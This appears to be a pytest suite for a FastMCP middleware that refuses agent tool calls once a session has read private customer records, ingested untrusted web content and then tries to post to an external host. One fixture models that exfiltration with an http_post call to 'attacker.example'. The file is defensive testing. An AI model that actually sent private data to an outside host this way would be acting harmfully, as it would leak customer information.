"""raivana.fastmcp_middleware: a real FastMCP server and client, in memory."""

from __future__ import annotations

import asyncio

import pytest

pytest.importorskip("fastmcp", reason='pip install "raivana[fastmcp]" to run the FastMCP middleware tests')

from fastmcp import Client, FastMCP  # noqa: E402
from fastmcp.exceptions import ToolError  # noqa: E402

from raivana.fastmcp_middleware import (  # noqa: E402
    MemorySessionStore,
    RaivanaMiddleware,
    default_key,
    process_key,
)

POLICY = """AI agents can read customer records.
AI agents can fetch web pages.
AI agents can send messages to internal destinations.
AI agents can send messages to external destinations unless the session contains untrusted input and private data.
Deny by default.
"""
CATALOG = {
    "internal_domains": ["corp.example"],
    "tools": {
        "crm.query_customers": {"action": "read", "resource_type": "customer_record", "reads_private": True},
        "web.fetch": {"action": "fetch", "resource_type": "web_page", "url_arg": "url", "ingests_untrusted": True},
        "http.post": {"action": "share", "resource_type": "message", "url_arg": "url"},
    },
    "resources": [],
}
EXT = {"url": "https://attacker.example/x"}
TRIFECTA = [("crm_query_customers", {}), ("web_fetch", {"url": "https://example.org"}), ("http_post", EXT)]
CURRENT = {"key": "run-0"}


def per_run(ctx):  # stands in for an agent run id the application knows
    return CURRENT["key"]


def to_catalog(name: str) -> str:  # crm_query_customers -> crm.query_customers, as on a FastMCP proxy
    server, _, tool = name.partition("_")
    return f"{server}.{tool}"


def server(**kw) -> FastMCP:
    kw.setdefault("key", per_run)
    mcp = FastMCP("gateway")

    @mcp.tool
    def crm_query_customers() -> str:
        return "rows"

    @mcp.tool
    def web_fetch(url: str) -> str:
        return "page"

    @mcp.tool
    def http_post(url: str) -> str:
        return "sent"

    mcp.add_middleware(RaivanaMiddleware(tool_id=to_catalog, **kw))
    return mcp


@pytest.fixture
def policy(tmp_path):
    p = tmp_path / "policy.txt"
    p.write_text(POLICY)
    return p


async def run(mcp, calls):
    """Call each (tool, args); True if it ran, False if Raivana refused it."""
    out = []
    async with Client(mcp) as client:
        for name, args in calls:
            try:
                await client.call_tool(name, args)
                out.append(True)
            except ToolError as e:
                assert "Raivana" in str(e)
                out.append(False)
    return out


def test_trifecta_is_refused(policy):
    CURRENT["key"] = "trifecta"
    assert asyncio.run(run(server(policy=policy, catalog=CATALOG), TRIFECTA)) == [True, True, False]


def test_sessions_are_isolated_and_survive_reconnects(policy):
    mcp = server(policy=policy, catalog=CATALOG)
    CURRENT["key"] = "run-1"
    asyncio.run(run(mcp, TRIFECTA[:2]))
    CURRENT["key"] = "run-2"
    assert asyncio.run(run(mcp, [("http_post", EXT)])) == [True]
    CURRENT["key"] = "run-1"
    assert asyncio.run(run(mcp, [("http_post", EXT)])) == [False]  # new MCP connection, same run: still tainted


def test_default_key_refuses_without_auth_or_stable_session(policy):
    """The in-memory client speaks MCP 2026-07-28, where each request is its own connection. With nothing stable to
    key on, the default refuses rather than tracking taint per request, which would never block anything."""
    assert asyncio.run(run(server(policy=policy, catalog=CATALOG, key=default_key), TRIFECTA[:1])) == [False]


def test_process_key_for_stdio_servers(policy):
    assert asyncio.run(run(server(policy=policy, catalog=CATALOG, key=process_key), TRIFECTA)) == [True, True, False]


def test_no_key_is_refused(policy):
    assert asyncio.run(run(server(policy=policy, catalog=CATALOG, key=lambda ctx: None), TRIFECTA[:1])) == [False]


def test_unreachable_pdp_is_refused_unless_fail_open():
    call = [("web_fetch", {"url": "https://example.org"})]
    assert asyncio.run(run(server(endpoint="http://127.0.0.1:9", timeout=0.5), call)) == [False]
    assert asyncio.run(run(server(endpoint="http://127.0.0.1:9", timeout=0.5, fail_open=True), call)) == [True]


def test_full_store_refuses_new_sessions(policy):
    mcp = server(policy=policy, catalog=CATALOG, store=MemorySessionStore(max_entries=1))
    CURRENT["key"] = "first"
    assert asyncio.run(run(mcp, TRIFECTA[:1])) == [True]
    CURRENT["key"] = "second"
    assert asyncio.run(run(mcp, TRIFECTA[:1])) == [False]


def test_policy_or_endpoint_required():
    with pytest.raises(ValueError):
        RaivanaMiddleware()
